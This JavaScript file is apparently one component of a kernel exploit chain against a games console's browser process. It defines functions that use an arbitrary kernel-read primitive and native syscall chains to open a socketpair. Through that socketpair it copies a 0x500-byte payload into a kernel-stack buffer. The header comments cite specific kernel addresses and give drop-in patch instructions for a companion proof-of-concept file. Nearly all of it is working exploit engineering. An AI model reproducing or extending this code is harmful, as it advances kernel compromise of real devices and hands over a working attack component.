// plant_copy_v2.js — bind-free, synchronous arena->WBUF 0x500 plant copy.
//
// Reference impl for the dce_cap62.js copy site. The probe (dce_cap62.js) is concatenated,
// not require()'d, so the WINNER is INLINED into dce_cap62.js (poc_copy_setup + the copy
// block) — this file is the canonical, node-checkable source of that logic, and the
// socketpair-fd setup it documents is driven by the one-line hook added to native/boot.js:
//   if (typeof poc_copy_setup === 'function') { try { poc_copy_setup(); } catch (e) {…} }
// placed right after native_context is built, BEFORE the capture/fire pass loop.
//
// ─────────────────────────────────────────────────────────────────────────────
// WINNER — socketpair(PF_LOCAL, SOCK_STREAM) + write + read   (dual-fd, bind-free)
// ─────────────────────────────────────────────────────────────────────────────
// ON-CONSOLE RESULT (decisive, 2026-12-17): the shm_open+pwrite+pread carrier HANGS —
// BATCH1 never completes (stops at C1_SAVE/SETTER_RETURN pass=1, never reaches poc_run2),
// even on fresh post-restart memory and with RECLAIM 64->16 (so NOT batch-size/OOM). The
// pread blocks and the WebProcess is eventually OOM-killed. => SHM_ANON fo_read/fo_write
// are NOT synchronous copyin/copyout in this firmware (the static "object-uiomove, no
// msleep" read was wrong on-console). The UDP carrier previously REACHED poc_run2
// (gate=CLEAN) on comparable memory. The socketpair carrier below is the fix: UNIX
// socket write()/read() ARE genuinely synchronous (soo_write/soo_read, no gate, no bind).
//
// Kernel evidence that socketpair is reachable (14.22/kernel.elf):
//   • sys_socketpair (0xffffffff8073a6e0) has NO authid/sandbox gate: it socreate()s two
//     sockets via the same socreate `socket` uses, finit()s them, and copyout()s BOTH fds
//     to uap->rsv (sub_80460E00). The bind block lives in the bind-specific kern_bind path
//     (sys_bind sub_80739470 -> sub_807395D0), not the generic socket layer, so socketpair
//     (which never binds) is unaffected.
//   • write #4 / read #3 on a unix socket hit soo_write/soo_read (socket fileops
//     0xffffffff81cf9ce8) — no gate, synchronous sockbuf copy.
//
// Two-fd problem (the forward machinery only propagates rax, so a second fd is lost WITHIN
// one chain) is solved ACROSS calls: socketpair copyouts BOTH fds to memory (rsv), so a
// one-shot SELF-CONTAINED native_call (its own 3-pass capture/arm/disarm — NOT nested in
// a fire pass, which would corrupt the per-pass arm) creates the pair, and JS reads rfd/wfd
// from the live kernel VA via read32() (the arbitrary-read primitive — NOT stage_view,
// which mirrors the JS stage_raw buffer, not the kernel copyout target). The resolved fds
// are then baked as constants into write()/read() at the fire chain's copy slot. pipe()
// cannot do this (raw syscall returns fd1 in rdx, uncapturable) — hence the old PIPEFD+1.

const SYS_SOCKETPAIR = 0x87; // 135

const PLANT_COPY_LEN = 0x500;        // ENTRY@+0 (0x100 window) + BODY@+0x100 (<=0x400)
const COPY_FD_MAX = 0x2000;          // sanity bound for a resolved fd number

// SETUP (runs once per process, before the fire passes, via the boot.js hook).
// Fires a self-contained socketpair native_call and resolves both fds from the kernel rsv
// VA. Returns {rfd, wfd} or null (null => the copy site emits nothing => COPYLEN stays
// unseeded => the BATCH2 plant-landed gate ABORTS safely; never fires zeros into the kstack).
//   deps: { native_call, syscall_wrapper, return_offset, malloc, read32, u32,
//           af_unix, sock_stream, attempts }
// In dce_cap62.js these are the ambient globals (native_call, t.syscall_wrapper, RESULT_OFF,
// malloc, read32, u32, AF_UNIX, SOCK_STREAM); `attempts` retries cold-start STACK_UNSTABLE
// (native_call's own 3-pass capture warms the setter).
function resolve_copy_socketpair(deps) {
  const rsv = deps.malloc(8); // int rsv[2]
  const attempts = deps.attempts || 4;
  let rc = -1n;
  for (let i = 0; i < attempts; i++) {
    try {
      rc = deps.native_call(
        deps.syscall_wrapper,
        [deps.af_unix, deps.sock_stream, 0, rsv],
        deps.return_offset,
        SYS_SOCKETPAIR
      );
    } catch (e) {
      continue; // cold-start capture instability: retry
    }
    // read the two fds from the LIVE kernel VA (copyout target), not from stage_view
    const rfd = deps.u32(deps.read32(Number(rsv)));
    const wfd = deps.u32(deps.read32(Number(rsv) + 4));
    if ((rc & 0xffffffffn) === 0n && rfd !== wfd && rfd > 2 && rfd < COPY_FD_MAX && wfd > 2 && wfd < COPY_FD_MAX) {
      return { rfd: rfd, wfd: wfd, rc: rc };
    }
  }
  return null;
}

// BUILD (at the fire chain's copy slot). Pushes write(wfd,scratch,len) then
// read(rfd,dst,len) with the JS-resolved fds baked in. write buffers len (< unix sockbuf
// sndspace 8192) synchronously; read drains it into dst (WBUF) verbatim at +0. read's rax
// (== len) is captured to lenSlot (COPYLEN) for the plant-landed safety gate.
//   sc  : the dce_cap62 sc() helper (bound to targets.syscall_wrapper / store_rax).
//   SYS : { read, write } syscall numbers (SYSCALL.read / SYSCALL.write).
function build_plant_copy_socketpair(c, sc, SYS, pair, scratch, dst, lenSlot, len) {
  len = len || PLANT_COPY_LEN;
  c.push(sc(SYS.write, [pair.wfd, scratch, len]));                     // arena  -> peer sockbuf
  c.push(sc(SYS.read, [pair.rfd, dst, len], { store_abs: [lenSlot] })); // sockbuf -> WBUF (capture rax)
}

// ─────────────────────────────────────────────────────────────────────────────
// Exact drop-in for dce_cap62.js (pi-automode currently SOFT-DENYs edits to that file;
// apply with user authorization). boot.js already carries the poc_copy_setup hook.
//
// 1) replace  `const SYS_PREAD = 0x1db, SYS_PWRITE = 0x1dc; …`  with:
//      let COPY_FDS = null;   // {rfd,wfd} AF_UNIX socketpair (bind-free arena->WBUF carrier)
//
// 2) add, just before `function poc_run()`:
//      function poc_copy_setup() {
//        if (!DOFIRE || COPY_FDS) return;                 // fire-only; once per process
//        const t = native_context.targets;
//        COPY_FDS = resolve_copy_socketpair({
//          native_call, syscall_wrapper: t.syscall_wrapper, return_offset: RESULT_OFF,
//          malloc, read32, u32, af_unix: AF_UNIX, sock_stream: SOCK_STREAM, attempts: 4,
//        });
//        beacon('COPYFDS', COPY_FDS
//          ? ('socketpair OK rfd=' + COPY_FDS.rfd + ' wfd=' + COPY_FDS.wfd)
//          : 'socketpair FAILED -> plant will ABORT safely (no fire)');
//        flush_beacons();
//      }
//
// 3) replace the shm copy block (the `if (TERMTEST && DOFIRE){ …cftr/cpw/cpr/ccl/cso… }`)
//    with:
//      let copy_scratch = 0;
//      if (TERMTEST && DOFIRE) {
//        copy_scratch = malloc(0x500);
//        if (COPY_FDS) {
//          build_plant_copy_socketpair(c, sc, { read: SYSCALL.read, write: SYSCALL.write },
//                                      COPY_FDS, copy_scratch, WBUF, COPYLEN, 0x500);
//        }
//      }
//
// 4) flags:  const RECLAIM = 64;   const FORCELEAK = true;  (safe leak-only dry-run)
//
// Nothing else changes: the plant is still write64()'d into copy_scratch in the CLEAN
// RESUME block, and the BATCH2 plant-landed gate (rxlen = read32(COPYLEN)) still reads
// 0x500 on success. No nanosleep.
// ─────────────────────────────────────────────────────────────────────────────

if (typeof module !== 'undefined' && module.exports) {
  module.exports = {
    resolve_copy_socketpair,
    build_plant_copy_socketpair,
    SYS_SOCKETPAIR,
    PLANT_COPY_LEN,
  };
}
